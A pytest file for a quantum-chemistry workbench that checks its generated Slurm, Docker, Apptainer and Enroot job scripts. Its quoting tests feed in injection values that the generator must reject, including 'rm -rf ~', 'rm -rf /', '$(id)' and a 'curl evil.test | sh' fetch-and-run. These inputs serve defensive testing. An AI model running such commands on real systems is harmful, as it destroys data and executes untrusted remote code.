import shutil
import subprocess
import time
from pathlib import Path

import pytest

from qchem_workbench.core.bundle import EngineImage
from qchem_workbench.jobs.targets import MailConfig, SlurmConfig
from qchem_workbench.remote.jobscript import RunSpec, slurm_script, workstation_script, ws_helper

JOB = "0f8fad5b-d9cb-469f-a165-70867728950e"
ROOT = "/home/clg_test/qcw"
DIGEST = "sha256:" + "b" * 64
SIF = EngineImage(reference=f"{ROOT}/images/qcw-engine-bbbbbbbbbbbb.sif", digest=DIGEST)
RUN = (f"apptainer run --containall --cleanenv --net --network none --nv "
       f"--env QCW_GPU_ASSIGNED=1 --bind {ROOT}/jobs/{JOB}:/bundle --bind {ROOT}/cache:/cache "
       "--env OMP_NUM_THREADS=8 "
       f"--env QCW_IMAGE_REFERENCE={SIF.reference} --env QCW_IMAGE_DIGEST={DIGEST} "
       f"{SIF.reference} /bundle")
# A batch shell can start without the module command, so every script that loads one adds it.
MODULE_COMMAND = """\
if ! type module >/dev/null 2>&1; then
  for f in /etc/profile.d/lmod.sh /etc/profile.d/modules.sh /usr/share/lmod/lmod/init/bash; do
    if [ -f "$f" ]; then . "$f"; fi
  done
fi
if ! type module >/dev/null 2>&1 && [ -f /etc/profile ]; then . /etc/profile; fi
"""
BODY = f"""\
JOB={ROOT}/jobs/{JOB}
STATE="$JOB/qcw-state"
mkdir -p "$STATE" "$JOB/output" {ROOT}/cache
echo "${{SLURM_JOB_ID:-}}" > "$STATE/slurm_job_id"
date -u +%Y-%m-%dT%H:%M:%SZ > "$STATE/started_at"
{MODULE_COMMAND}module load apptainer/1.4.5
{RUN}
rc=$?
echo "$rc" > "$STATE/exit_code"
date -u +%Y-%m-%dT%H:%M:%SZ > "$STATE/finished_at"
# The runner exits 0 for a completed result and 2 for a failed calculation; both mean it
# finished and wrote output/result.json, which the workbench reads.
if [ "$rc" -eq 0 ] || [ "$rc" -eq 2 ]; then exit 0; fi
exit "$rc"
"""


def _spec(**fields):
    base = dict(job_id=JOB, root=ROOT, cpus=8, image=SIF, engine="real", runtime="apptainer",
                modules=("apptainer/1.4.5",), gpu="all")
    return RunSpec(**{**base, **fields})


def test_a_slurm_script_has_the_documented_directives_and_body():
    slurm = SlurmConfig(partition="compute", account="def-lab", mem_per_job="16G",
                        gpus_per_job=1, gpu_type="a100",
                        mail=MailConfig(user="researcher@example.org"),
                        extra_directives=("--qos=normal",))
    assert slurm_script(_spec(), slurm, begin_seconds=3600, gpus=1, version="0.1.0") == f"""\
#!/bin/bash
#SBATCH --job-name=qcw-{JOB}
#SBATCH --output={ROOT}/jobs/{JOB}/qcw-state/slurm-%j.out
#SBATCH --chdir={ROOT}/jobs/{JOB}
#SBATCH --nodes=1
#SBATCH --ntasks=1
#SBATCH --no-requeue
#SBATCH --cpus-per-task=8
#SBATCH --time=24:00:00
#SBATCH --mem=16G
#SBATCH --partition=compute
#SBATCH --account=def-lab
#SBATCH --gres=gpu:a100:1
#SBATCH --begin=now+3600
#SBATCH --mail-type=END,FAIL
#SBATCH --mail-user=researcher@example.org
#SBATCH --qos=normal
# Written by Quachem Workbench 0.1.0 for job {JOB}.
""" + BODY


def test_a_cpu_slurm_job_without_options_has_only_the_required_directives():
    script = slurm_script(_spec(gpu=None, modules=()), SlurmConfig(mem_per_job=None),
                          begin_seconds=None, gpus=0, version="0.1.0")
    directives = [line for line in script.splitlines() if line.startswith("#SBATCH")]
    assert directives == [f"#SBATCH --job-name=qcw-{JOB}",
                          f"#SBATCH --output={ROOT}/jobs/{JOB}/qcw-state/slurm-%j.out",
                          f"#SBATCH --chdir={ROOT}/jobs/{JOB}", "#SBATCH --nodes=1",
                          "#SBATCH --ntasks=1", "#SBATCH --no-requeue",
                          "#SBATCH --cpus-per-task=8",
                          "#SBATCH --time=24:00:00"]
    assert " --nv " not in script and "module load" not in script
    assert "QCW_GPU_ASSIGNED" not in script


def test_a_slurm_target_with_default_settings_asks_for_16g_per_job():
    script = slurm_script(_spec(gpu=None, modules=()), SlurmConfig(), begin_seconds=None,
                          gpus=0, version="0.1.0")
    assert "#SBATCH --mem=16G" in script.splitlines()


def test_turning_off_network_isolation_drops_the_network_options():
    script = slurm_script(_spec(isolate_network=False), SlurmConfig(), begin_seconds=None,
                          gpus=1, version="0.1.0")
    assert "--net" not in script


def test_a_stub_job_only_sleeps_and_needs_no_image():
    script = slurm_script(_spec(engine="stub", image=None), SlurmConfig(), begin_seconds=None,
                          gpus=0, version="0.1.0")
    assert "\nsleep 5\nrc=$?\n" in script
    assert "apptainer" not in script and "module load" not in script


def test_a_workstation_docker_script_runs_the_image_by_id_with_one_gpu():
    image = EngineImage(reference="qcw-engine:0.1.0", digest=DIGEST)
    script = workstation_script(_spec(runtime="docker", image=image, modules=(), gpu="1"),
                                version="0.1.0")
    assert script.splitlines()[0] == "#!/bin/sh"
    assert (f"\ndocker run --rm --name qcw-{JOB} --label qcw.job_id={JOB} --network none "
            f"--user \"$(id -u):$(id -g)\" -v {ROOT}/jobs/{JOB}:/bundle "
            "-v qcw-cupy-cache:/cache --cpus 8 -e OMP_NUM_THREADS=8 "
            "-e QCW_IMAGE_REFERENCE=qcw-engine:0.1.0 "
            f"-e QCW_IMAGE_DIGEST={DIGEST} -e QCW_GPU_ASSIGNED=1 --gpus device=1 {DIGEST} "
            "/bundle\n") in script
    assert "SLURM_JOB_ID" not in script


def test_a_workstation_apptainer_script_limits_the_gpu_with_cuda_visible_devices():
    script = workstation_script(_spec(modules=(), gpu="1"), version="0.1.0")
    assert " --nv --env CUDA_VISIBLE_DEVICES=1 --env QCW_GPU_ASSIGNED=1 " in script


SQSH = EngineImage(reference=f"{ROOT}/images/qcw-engine-bbbbbbbbbbbb.sqsh", digest=DIGEST)
SRUN = (f"srun --cpus-per-task=8 --container-image={SQSH.reference} --container-mounts=\"$MOUNTS\" "
        "--container-workdir=/bundle --container-readonly --no-container-mount-home "
        "--no-container-remap-root --container-unshare=net /bin/sh -c "
        f"'grep -qx {DIGEST} /qcw-image 2>/dev/null || {{ echo \"The job did not start inside "
        "the engine image.\" >&2; exit 97; }; exec python -m qchem_workbench.runner /bundle'")
ENROOT_LINES = f"""\
mkdir -p "$STATE" "$JOB/output" {ROOT}/cache
echo "${{SLURM_JOB_ID:-}}" > "$STATE/slurm_job_id"
date -u +%Y-%m-%dT%H:%M:%SZ > "$STATE/started_at"
{MODULE_COMMAND}module load gcc/13
MOUNTS={ROOT}/jobs/{JOB}:/bundle,{ROOT}/cache:/cache
if [ -d /etc/slurm ]; then MOUNTS="/etc/slurm,$MOUNTS"; fi
export OMP_NUM_THREADS=8 QCW_IMAGE_REFERENCE={SQSH.reference} QCW_IMAGE_DIGEST={DIGEST}
export QCW_GPU_ASSIGNED=1
{SRUN}
rc=$?
"""


def test_an_enroot_slurm_job_runs_the_image_with_srun_and_checks_it_is_inside_it():
    script = slurm_script(_spec(runtime="enroot", image=SQSH, modules=("gcc/13",)),
                          SlurmConfig(), begin_seconds=None, gpus=1, version="0.1.0")
    assert ENROOT_LINES in script
    assert "#SBATCH --gres=gpu:1" in script and "apptainer" not in script


def test_an_enroot_job_on_an_image_named_in_the_settings_checks_only_that_qcw_image_exists():
    script = slurm_script(_spec(runtime="enroot", image=SQSH, image_check="exists"),
                          SlurmConfig(), begin_seconds=None, gpus=0, version="0.1.0")
    assert ("/bin/sh -c '[ -e /qcw-image ] || { echo \"The job did not start inside the engine "
            "image.\" >&2; exit 97; }; exec python -m qchem_workbench.runner /bundle'\n") in script
    assert "grep -qx" not in script


def test_an_enroot_job_without_network_isolation_shares_the_node_network():
    script = slurm_script(_spec(runtime="enroot", image=SQSH, isolate_network=False),
                          SlurmConfig(), begin_seconds=None, gpus=0, version="0.1.0")
    assert "--container-unshare" not in script and "--container-readonly" in script


def test_an_enroot_script_refuses_an_image_path_with_shell_characters():
    from qchem_workbench.remote.commands import UnsafeCommand

    image = EngineImage(reference=f"{ROOT}/images/x.sqsh' $(id)", digest=DIGEST)
    with pytest.raises(UnsafeCommand, match="image reference"):
        slurm_script(_spec(runtime="enroot", image=image), SlurmConfig(), begin_seconds=None,
                     gpus=0, version="0.1.0")


SH = shutil.which("sh")


def _posix(path):
    text = path.as_posix()
    return "/" + text[0].lower() + text[2:] if text[1:2] == ":" else text  # Git for Windows


@pytest.mark.skipif(SH is None, reason="needs a POSIX sh")
@pytest.mark.parametrize("runner_rc, script_rc", [(0, 0), (2, 0), (1, 1), (137, 137)])
def test_the_job_script_records_the_runner_exit_code_and_exits_zero_only_when_it_finished(
        tmp_path, runner_rc, script_rc):
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    fake = bin_dir / "apptainer"
    fake.write_text(f'#!/bin/sh\necho "$@" > "$(dirname "$0")/args"\nexit {runner_rc}\n',
                    encoding="utf-8", newline="\n")
    fake.chmod(0o755)
    spec = RunSpec(job_id=JOB, root=_posix(tmp_path), cpus=2, image=SIF, engine="real",
                   runtime="apptainer")
    script = tmp_path / "job.sh"
    script.write_text(slurm_script(spec, SlurmConfig(), begin_seconds=None, gpus=0,
                                   version="0.1.0"), encoding="utf-8", newline="\n")
    env = {"PATH": f"{_posix(bin_dir)}:/usr/bin:/bin", "SLURM_JOB_ID": "4242"}
    proc = subprocess.run([SH, str(script)], env=env, capture_output=True, text=True)
    state = tmp_path / "jobs" / JOB / "qcw-state"
    assert proc.returncode == script_rc
    assert (state / "exit_code").read_text().strip() == str(runner_rc)
    assert (state / "slurm_job_id").read_text().strip() == "4242"
    assert (bin_dir / "args").read_text().split()[-1] == "/bundle"


@pytest.mark.skipif(SH is None, reason="needs a POSIX sh")
@pytest.mark.parametrize("image_check", ["digest", "exists"])
def test_an_enroot_job_that_pyxis_ran_on_the_node_itself_records_exit_code_97(tmp_path,
                                                                               image_check):
    # When the container fails to start, Pyxis runs the command on the node, where /qcw-image
    # does not exist; this stand-in srun does the same by dropping every --container option.
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    fake = bin_dir / "srun"
    fake.write_text('#!/bin/sh\nwhile [ "${1#--}" != "$1" ]; do shift; done\nexec "$@"\n',
                    encoding="utf-8", newline="\n")
    fake.chmod(0o755)
    spec = RunSpec(job_id=JOB, root=_posix(tmp_path), cpus=2, image=SQSH, engine="real",
                   runtime="enroot", image_check=image_check)
    script = tmp_path / "job.sh"
    script.write_text(slurm_script(spec, SlurmConfig(), begin_seconds=None, gpus=0,
                                   version="0.1.0"), encoding="utf-8", newline="\n")
    env = {"PATH": f"{_posix(bin_dir)}:/usr/bin:/bin", "SLURM_JOB_ID": "4242"}
    proc = subprocess.run([SH, str(script)], env=env, capture_output=True, text=True)
    state = tmp_path / "jobs" / JOB / "qcw-state"
    assert proc.returncode == 97
    assert (state / "exit_code").read_text().strip() == "97"
    assert "The job did not start inside the engine image." in proc.stderr


@pytest.mark.skipif(SH is None or shutil.which("setsid") is None,
                    reason="needs a POSIX sh with setsid (Linux)")
def test_the_workstation_helper_starts_reports_and_cancels_a_job(tmp_path):
    job = tmp_path / "jobs" / JOB
    job.mkdir(parents=True)
    (job / "job.sh").write_text("#!/bin/sh\nsleep 30\n", encoding="utf-8", newline="\n")
    helper = job / "qcw-ws.sh"
    helper.write_text(ws_helper(), encoding="utf-8", newline="\n")

    def run(verb):
        return subprocess.run([SH, str(helper), verb], capture_output=True, text=True).stdout

    assert run("start").startswith("started ")
    time.sleep(0.5)
    assert run("status").startswith("running ")
    assert run("cancel").strip() == "cancelled"
    time.sleep(0.5)
    assert run("status").strip() == "cancelled"


LINUX_HELPER = pytest.mark.skipif(
    SH is None or shutil.which("setsid") is None or not Path("/proc/self/stat").exists(),
    reason="needs a POSIX sh with setsid and /proc (Linux)")


def _helper_job(tmp_path, body):
    job = tmp_path / "jobs" / JOB
    job.mkdir(parents=True)
    (job / "job.sh").write_text("#!/bin/sh\n" + body, encoding="utf-8", newline="\n")
    helper = job / "qcw-ws.sh"
    helper.write_text(ws_helper(), encoding="utf-8", newline="\n")

    def run(verb):
        done = subprocess.run([SH, str(helper), verb], capture_output=True, text=True)
        return done.stdout.strip()
    return job / "qcw-state", run


@LINUX_HELPER
def test_the_helper_reports_a_job_that_outlives_the_process_that_started_it(tmp_path):
    state, run = _helper_job(tmp_path, 'sleep 1\necho 0 > "$(dirname "$0")/qcw-state/exit_code"\n')
    assert run("start").startswith("started ")  # the starting process has exited
    assert run("status") == f"running {(state / 'pid').read_text().strip()}"
    time.sleep(2)
    assert run("status") == "exited 0"


@LINUX_HELPER
def test_the_helper_never_takes_a_reused_process_id_for_the_job(tmp_path):
    state, run = _helper_job(tmp_path, "sleep 30\n")
    assert run("start").startswith("started ")
    run("cancel")
    (state / "cancelled").unlink()
    # Another process now holds an ID the helper recorded, with a different start time.
    other = subprocess.Popen(["sleep", "30"])
    try:
        (state / "pid").write_text(f"{other.pid}\n", encoding="utf-8")
        assert run("status") == "vanished"
        run("cancel")
        time.sleep(0.2)
        assert other.poll() is None  # the cancel left the other process alone
    finally:
        other.kill()
        other.wait()


@LINUX_HELPER
def test_the_helper_starts_a_job_only_once(tmp_path):
    _, run = _helper_job(tmp_path, "sleep 30\n")
    assert run("start").startswith("started ")
    assert run("start") == ""
    run("cancel")


@LINUX_HELPER
def test_cancelling_a_job_that_has_finished_leaves_it_finished(tmp_path):
    state, run = _helper_job(tmp_path, 'echo 0 > "$(dirname "$0")/qcw-state/exit_code"\n')
    run("start")
    time.sleep(0.5)
    assert run("cancel") == "exited 0"
    assert run("status") == "exited 0"


# Quoting: every value written into a script is checked against the quoting-free word set -----

from qchem_workbench.remote.commands import UnsafeCommand  # noqa: E402


@pytest.mark.parametrize("field, value", [
    ("root", "/home/x; rm -rf ~"), ("root", "/home/$(id)/qcw"), ("root", "/home/a b/qcw"),
    ("job_id", "../../etc"), ("modules", ("apptainer; id",)), ("modules", ("a`id`",)),
    ("gpu", "0; rm -rf /"), ("gpu", "$(id)"),
])
def test_a_script_refuses_a_run_value_with_shell_characters(field, value):
    with pytest.raises(UnsafeCommand):
        slurm_script(_spec(**{field: value}), SlurmConfig(), begin_seconds=None, gpus=0,
                     version="0.1.0")


def test_a_script_refuses_an_image_reference_with_shell_characters():
    bad = EngineImage(reference="/x/img.sif; curl evil.test | sh", digest=DIGEST)
    with pytest.raises(UnsafeCommand):
        workstation_script(_spec(image=bad), version="0.1.0")


@pytest.mark.parametrize("slurm", [
    SlurmConfig.model_construct(partition="compute; id", time_limit="24:00:00",
                                extra_directives=(), gpus_per_job=0),
    SlurmConfig.model_construct(account="$(id)", time_limit="24:00:00", extra_directives=(),
                                gpus_per_job=0),
    SlurmConfig.model_construct(time_limit="1:00\n#SBATCH --wrap=id", extra_directives=(),
                                gpus_per_job=0),
    SlurmConfig.model_construct(time_limit="1:00", extra_directives=("--qos=a\nid",),
                                gpus_per_job=0),
    SlurmConfig.model_construct(time_limit="1:00", mem_per_job="1G;id", extra_directives=(),
                                gpus_per_job=0),
])
def test_a_script_refuses_slurm_settings_that_were_not_validated_and_hold_shell_characters(
        slurm):
    with pytest.raises(UnsafeCommand):
        slurm_script(_spec(), slurm, begin_seconds=None, gpus=0, version="0.1.0")


def test_a_script_refuses_a_version_with_shell_characters():
    with pytest.raises(UnsafeCommand):
        workstation_script(_spec(), version="0.1.0; id")


@LINUX_HELPER
def test_two_starts_at_once_launch_the_job_only_once(tmp_path):
    state, _ = _helper_job(tmp_path, 'echo run >> "$(dirname "$0")/qcw-state/runs"\nsleep 5\n')
    helper = state.parent / "qcw-ws.sh"
    starts = [subprocess.Popen([SH, str(helper), "start"], stdout=subprocess.PIPE,
                               stderr=subprocess.PIPE, text=True) for _ in range(4)]
    outcomes = sorted(p.wait(30) for p in starts)
    for p in starts:
        p.communicate()
    try:
        assert outcomes == [0, 65, 65, 65]
        time.sleep(0.5)
        assert (state / "runs").read_text(encoding="utf-8") == "run\n"
    finally:
        subprocess.run([SH, str(helper), "cancel"], capture_output=True)


# Script jobs: no network on every runtime, the bundle read-only with only output/ writable, no
# kernel cache, and HOME and CuPy's cache in /tmp.

SCRIPT_RUN = (f"apptainer run --containall --cleanenv --net --network none "
              f"--bind {ROOT}/jobs/{JOB}:/bundle:ro "
              f"--bind {ROOT}/jobs/{JOB}/output:/bundle/output "
              f"--env OMP_NUM_THREADS=8 --env HOME=/tmp --env CUPY_CACHE_DIR=/tmp/qcw-cupy "
              f"--env QCW_IMAGE_REFERENCE={SIF.reference} --env QCW_IMAGE_DIGEST={DIGEST} "
              f"{SIF.reference} /bundle")
SCRIPT_BODY = f"""\
JOB={ROOT}/jobs/{JOB}
STATE="$JOB/qcw-state"
mkdir -p "$STATE" "$JOB/output"
echo "${{SLURM_JOB_ID:-}}" > "$STATE/slurm_job_id"
date -u +%Y-%m-%dT%H:%M:%SZ > "$STATE/started_at"
{MODULE_COMMAND}module load apptainer/1.4.5
{SCRIPT_RUN}
rc=$?
"""
SCRIPT_ENROOT_LINES = f"""\
mkdir -p "$STATE" "$JOB/output"
echo "${{SLURM_JOB_ID:-}}" > "$STATE/slurm_job_id"
date -u +%Y-%m-%dT%H:%M:%SZ > "$STATE/started_at"
{MODULE_COMMAND}module load gcc/13
MOUNTS={ROOT}/jobs/{JOB}:/bundle:ro,{ROOT}/jobs/{JOB}/output:/bundle/output
if [ -d /etc/slurm ]; then MOUNTS="/etc/slurm,$MOUNTS"; fi
export OMP_NUM_THREADS=8 HOME=/tmp CUPY_CACHE_DIR=/tmp/qcw-cupy \
QCW_IMAGE_REFERENCE={SQSH.reference} QCW_IMAGE_DIGEST={DIGEST}
{SRUN}
rc=$?
"""
SCRIPT_DOCKER = (f"\ndocker run --rm --name qcw-{JOB} --label qcw.job_id={JOB} "
                 "--label qcw.kind=script --network none --user \"$(id -u):$(id -g)\" "
                 "--read-only --tmpfs /tmp:rw,exec,size=8g "
                 "--pids-limit 4096 --cap-drop ALL --security-opt no-new-privileges "
                 f"-v {ROOT}/jobs/{JOB}:/bundle:ro -v {ROOT}/jobs/{JOB}/output:/bundle/output "
                 "--cpus 8 -e OMP_NUM_THREADS=8 -e HOME=/tmp -e CUPY_CACHE_DIR=/tmp/qcw-cupy "
                 "-e QCW_IMAGE_REFERENCE=qcw-engine:0.1.0 "
                 f"-e QCW_IMAGE_DIGEST={DIGEST} {DIGEST} /bundle\n")


def test_an_apptainer_script_job_mounts_the_bundle_read_only_and_has_no_cache_bind():
    text = slurm_script(_spec(script=True, gpu=None), SlurmConfig(), begin_seconds=None, gpus=0,
                        version="0.4.0")
    assert SCRIPT_BODY in text and f"{ROOT}/cache" not in text


def test_an_apptainer_script_job_has_no_network_even_when_the_target_allows_it():
    text = slurm_script(_spec(script=True, isolate_network=False, gpu=None), SlurmConfig(),
                        begin_seconds=None, gpus=0, version="0.4.0")
    assert SCRIPT_RUN in text


def test_a_gpu_apptainer_script_job_keeps_the_gpu_and_the_isolation():
    text = slurm_script(_spec(script=True, isolate_network=False, gpu="1"), SlurmConfig(),
                        begin_seconds=None, gpus=1, version="0.4.0")
    assert (f"apptainer run --containall --cleanenv --net --network none --nv "
            f"--env CUDA_VISIBLE_DEVICES=1 --env QCW_GPU_ASSIGNED=1 "
            f"--bind {ROOT}/jobs/{JOB}:/bundle:ro ") in text


def test_an_enroot_script_job_mounts_the_bundle_read_only_and_unshares_the_network():
    text = slurm_script(_spec(script=True, runtime="enroot", image=SQSH, isolate_network=False,
                              modules=("gcc/13",), gpu=None),
                        SlurmConfig(), begin_seconds=None, gpus=0, version="0.4.0")
    assert SCRIPT_ENROOT_LINES in text and f"{ROOT}/cache" not in text


def test_a_workstation_docker_script_job_has_the_local_script_isolation():
    image = EngineImage(reference="qcw-engine:0.1.0", digest=DIGEST)
    text = workstation_script(_spec(script=True, runtime="docker", image=image, modules=(),
                                    gpu=None, isolate_network=False), version="0.4.0")
    assert SCRIPT_DOCKER in text and "qcw-cupy-cache" not in text


def test_a_workstation_apptainer_script_job_has_no_network_even_when_the_target_allows_it():
    text = workstation_script(_spec(script=True, isolate_network=False, gpu=None),
                              version="0.4.0")
    assert SCRIPT_RUN in text and f"{ROOT}/cache" not in text


def test_a_stub_script_job_only_sleeps():
    text = slurm_script(_spec(script=True, engine="stub", image=None), SlurmConfig(),
                        begin_seconds=None, gpus=0, version="0.4.0")
    assert "\nsleep 5\nrc=$?\n" in text and "apptainer" not in text
